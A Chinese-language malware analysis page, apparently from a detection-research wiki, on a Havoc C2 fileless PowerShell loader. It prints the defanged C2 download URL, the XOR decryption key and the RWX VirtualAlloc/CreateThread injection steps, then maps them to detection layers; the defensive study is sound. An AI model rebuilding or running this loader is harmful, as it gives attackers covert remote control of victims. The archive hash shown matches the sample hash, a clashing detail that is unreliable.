---
title: "Windows 2026-08 Havoc C2（首次入库红队框架）无文件内存加载器 view.ps1（8 字节循环 XOR + VirtualAlloc RWX 线程注入实样）"
type: sample-analysis
track: "高危权限诱导"
platform: "Windows"
family: "HavocC2-Fileless-PS1"
sha256: "1b151dd1b1ca636550029602ee88eae182a4143fef630a608647f4b027051a9a"
first_seen: "2026-08-12"
source_pool: "live_malwarebazaar"
sample_on_disk: true
local_sample_path: "C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\1b151dd1b1ca6365\1b151dd1b1ca636550029602ee88eae182a4143fef630a608647f4b027051a9a.ps1"
local_archive_path: "C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\1b151dd1b1ca636550029602ee88eae182a4143fef630a608647f4b027051a9a.zip"
parent_page: "[APT] MuddyWater 劫持机构邮箱诱装Atera-SimpleHelp合法RMM远控.md"
attack_surface: ["Windows-PowerShell-Fileless-Shellcode", "PostExploit-C2-Framework-Abuse"]
coercion_mechanisms: ["generic-view-script-execution"]
evasion_techniques: ["8byte-cyclic-xor-shellcode-decrypt", "inline-csharp-pinvoke-virtualalloc-rwx-0x40", "zero-disk-footprint-memory-thread"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
analyzed_at: "2026-12-07"
---

# Windows 2026-08 Havoc C2（首次入库红队框架）无文件内存加载器 view.ps1（8 字节循环 XOR + VirtualAlloc RWX 线程注入实样）

## 1. 样本档案与本地落盘索引

| 字段 | 实测核验值 |
| :--- | :--- |
| **SHA-256（解包实样）** | `1b151dd1b1ca636550029602ee88eae182a4143fef630a608647f4b027051a9a` |
| **归档 SHA-256（MalwareBazaar）** | `1b151dd1b1ca636550029602ee88eae182a4143fef630a608647f4b027051a9a` |
| **原始文件名 / 类型** | `view.ps1` / `ps1`（`1,170` B） |
| **所属赛道 / 平台 / 家族** | `高危权限诱导` / `Windows` / `HavocC2-Fileless-PS1` |
| **首次捕获日期 / 情报标签** | `2026-08-12` / `93-152-223-39, Havoc, opendir, ps1` |
| **本地解包实样路径** | [1b151dd1b1ca636550029602ee88eae182a4143fef630a608647f4b027051a9a.ps1](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/1b151dd1b1ca6365/1b151dd1b1ca636550029602ee88eae182a4143fef630a608647f4b027051a9a.ps1) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\1b151dd1b1ca6365\1b151dd1b1ca636550029602ee88eae182a4143fef630a608647f4b027051a9a.ps1`) |
| **本地原始加密归档路径** | [1b151dd1b1ca636550029602ee88eae182a4143fef630a608647f4b027051a9a.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/1b151dd1b1ca636550029602ee88eae182a4143fef630a608647f4b027051a9a.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\1b151dd1b1ca636550029602ee88eae182a4143fef630a608647f4b027051a9a.zip`) |
| **挂载父页面** | [[[APT] MuddyWater 劫持机构邮箱诱装Atera-SimpleHelp合法RMM远控]] |

## 2. 实样深度逆向摘要

2026-08-12 实时捕获的 **全库首例开源红队指挥控制框架 `Havoc C2` 实战无文件加载器 `view.ps1`**（仅 1,170 字节）。脚本结构极其精炼凶狠：以拼接字符串从裸 IP **`hxxp://93[.]152[.]223[.]39:8089/akt1842[.]dat`** 纯内存下载 Shellcode 字节数组，使用 8 字节密钥 `@(75,55,109,81,50,112,76,57)` 循环异或解密，随后动态编译内联 C# 类 **`public class DocFix`** 调用 `VirtualAlloc(0, len, 0x3000, 0x40)` 申请 RWX 可读可写可执行内存、`Marshal.Copy` 拷贝并由 `[DocFix]::T`（`CreateThread`）+ `[DocFix]::W`（`WaitForSingleObject`）直接无文件驻留运行 `Havoc Demon`！

## 3. 二进制 / 静态结构硬证据

- **载体格式与大小**：`ps1` / `1,170` 字节
- **文件头魔数**：`0x246b3d5b`
- 完整 1.17 KB 无文件 RWX 注入源码铁证：`DownloadData('hxxp://93[.]152[.]223[.]39:8089/akt1842[.]dat')` + 8 字节循环 `-bxor` + `0x3000,0x40`（`MEM_COMMIT|RESERVE`, `PAGE_EXECUTE_READWRITE`）+ `[DocFix]::T` 创建内存线程。

## 4. 真实诱导与攻击链还原

由钓鱼 LNK/宏/ClickFix 拉起 `view.ps1` -> 零落盘下载解密 `Havoc` Shellcode -> 在 PowerShell 进程内分配 RWX 内存直接启动 `Havoc Demon` 交互式远控。

## 5. 四层端侧检测架构可解决性映射（`SG` / `HSDR` / `page-tagger` / `3B-Agent`）

- **可覆盖检测层**：`SG + HSDR + 3B-Agent`
- **分层拦截落点与评审支撑**：`SG` 针对 PowerShell 含 `DownloadData` + 循环 `-bxor` + `0x3000,0x40` + `Marshal::Copy` 100% 静态判黑；`HSDR` 对 `powershell.exe` 申请 `PAGE_EXECUTE_READWRITE` 并创建无模块背书线程秒级熔断。
